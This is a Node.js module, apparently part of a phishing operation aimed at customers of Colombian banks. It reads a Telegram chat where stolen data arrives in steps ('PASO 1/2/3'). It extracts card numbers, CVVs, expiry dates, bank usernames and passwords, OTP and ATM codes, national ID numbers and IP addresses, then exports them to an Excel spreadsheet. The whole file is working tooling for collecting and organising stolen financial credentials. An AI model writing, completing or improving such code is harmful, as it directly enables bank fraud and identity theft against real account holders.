const { TelegramClient } = require("telegram");
const { StringSession } = require("telegram/sessions");
const { Api } = require("telegram");
const XLSX = require("xlsx");

const apiId = parseInt(process.env.TG_API_ID);
const apiHash = process.env.TG_API_HASH;

// 👇 Pon aquí el ID del chat especial (Bancolombia/Davivienda)
// Si no lo sabes, lo puedes detectar porque el chat especial suele empezar por -100...
// O simplemente lo dejamos comparando con la variable de entorno.
const CHAT_ID_ESPECIAL = process.env.TELEGRAM_CHAT_ID_ESPECIAL || process.env.TELEGRAM_CHAT_ID_2;

async function generarExcelHistorial(chatIdMsg, tokenBot, responder) {
    const stringSession = new StringSession(process.env.TG_SESSION || "");
    const client = new TelegramClient(stringSession, apiId, apiHash, {
        connectionRetries: 5,
    });

    await client.connect();

    if (!(await client.checkAuthorization())) {
        await responder('❌ La sesión de Telegram expiró. Actualiza TG_SESSION.');
        await client.disconnect();
        return null;
    }

    await responder('✅ Sesión válida. Leyendo historial...');

    let peer;
    try {
        peer = await client.getEntity(chatIdMsg);
    } catch (e) {
        const id = String(chatIdMsg).startsWith("-100")
            ? String(chatIdMsg).replace("-100", "")
            : String(chatIdMsg);
        peer = new Api.PeerChannel({ channelId: BigInt(id) });
    }

    let messages = [];
    let totalLeidos = 0;
    const LIMITE_TOTAL = 5000;

    // 🛡️ LÓGICA CONDICIONAL: Si es el chat especial, usamos iterMessages para evitar el bucle
    const esChatEspecial = String(chatIdMsg) === String(CHAT_ID_ESPECIAL);

    if (esChatEspecial) {
        console.log("🛡️ Modo Seguro activado para el Chat Especial...");
        try {
            for await (const msg of client.iterMessages(peer, { limit: LIMITE_TOTAL })) {
                if (!msg.message) continue;
                
                if (msg.message.includes('SOLICITUD DE PAGO') || msg.message.includes('DATOS RECIBIDOS')) {
                    messages.push(msg);
                }
                
                totalLeidos++;
                if (totalLeidos % 100 === 0) {
                    console.log(`Leídos ${totalLeidos} mensajes...`);
                    await new Promise(r => setTimeout(r, 1000)); // Pausa de seguridad
                }
            }
        } catch (err) {
            console.error("Error en iterMessages:", err);
        }
    } else {
        console.log("⚡ Modo Rápido activado para el Chat Principal...");
        let offsetId = 0;
        const TAMANO_BLOQUE = 100;

        while (totalLeidos < LIMITE_TOTAL) {
            const bloque = await client.getMessages(peer, { 
                limit: TAMANO_BLOQUE, 
                offsetId: offsetId 
            });
            
            if (!bloque || bloque.length === 0) break;

            for (const msg of bloque) {
                if (!msg.message) continue;
                
                if (msg.message.includes('SOLICITUD DE PAGO') || msg.message.includes('DATOS RECIBIDOS')) {
                    messages.push(msg);
                }
                
                offsetId = msg.id;
                totalLeidos++;
            }

            console.log(`Leídos ${totalLeidos} mensajes...`);
            await new Promise(r => setTimeout(r, 1500)); 
        }
    }

    await client.disconnect();

    await responder(`📥 Mensajes procesados: ${totalLeidos} | Solicitudes encontradas: ${messages.length}`);

    // --- AGRUPACIÓN Y EXTRACCIÓN DE DATOS ---
    const grupos = {};
    const regexID = /(?:<b>)?ID:(?:<\/b>)?\s*(?:<code>)?([A-Z0-9\-]+)/i;

    for (const msg of messages) {
        const texto = msg.message;
        const match = texto.match(regexID);
        if (match) {
            const solId = match[1].trim();
            if (!grupos[solId]) grupos[solId] = [];
            grupos[solId].push({
                texto: texto,
                fecha: new Date(msg.date * 1000).toLocaleString('es-CO', { timeZone: 'America/Bogota' }),
                paso: texto.includes('PASO 1') ? 'tarjeta'
                    : texto.includes('PASO 2') ? 'credenciales'
                    : 'otp'
            });
        }
    }

    const filas = [];
    const extraer = (texto, etiqueta) => {
        const etiquetaEsc = etiqueta.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
        let re = new RegExp(`<b>${etiquetaEsc}:<\\/b>\\s*(?:<code>)?([^<\\n]*)`, 'i');
        let m = texto.match(re);
        if (m) return m[1].trim();
        re = new RegExp(`${etiquetaEsc}:\\s*([^\\n]*)`, 'i');
        m = texto.match(re);
        return m ? m[1].trim() : '';
    };

    for (const [id, msgs] of Object.entries(grupos)) {
        msgs.sort((a, b) => new Date(a.fecha) - new Date(b.fecha));
        const t = msgs.find(m => m.paso === 'tarjeta') || msgs[0];
        const c = msgs.find(m => m.paso === 'credenciales');
        const o = msgs.find(m => m.paso === 'otp');

        let otpVal = '';
        if (o) otpVal = extraer(o.texto, 'OTP')
            || extraer(o.texto, 'CLAVE ATM')
            || extraer(o.texto, 'CLAVE DINÁMICA')
            || extraer(o.texto, 'CÓDIGO SMS');

        filas.push({
            'ID de solicitud': id,
            'Titular de la tarjeta': extraer(t.texto, 'Titular'),
            'Número de tarjeta': extraer(t.texto, 'Tarjeta'),
            'CVV': extraer(t.texto, 'CVV'),
            'Vencimiento': extraer(t.texto, 'Vence'),
            'Marca': extraer(t.texto, 'Marca'),
            'Banco emisor': extraer(t.texto, 'Banco'),
            'Usuario banco': c ? extraer(c.texto, 'Usuario') : '',
            'Contraseña banco': c ? extraer(c.texto, 'Contraseña') : '',
            'OTP / Clave ATM / Clave dinámica': otpVal,
            'Solicitante': extraer(t.texto, 'Solicitante'),
            'Cédula solicitante': extraer(t.texto, 'Cédula'),
            'IP': extraer(t.texto, 'IP'),
            'Paso': o ? 'otp' : (c ? 'credenciales' : 'crear')
        });
    }

    const hoja = XLSX.utils.json_to_sheet(filas);
    const libro = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(libro, hoja, 'Historial');
    return XLSX.write(libro, { type: 'buffer', bookType: 'xlsx' });
}

module.exports = { generarExcelHistorial };
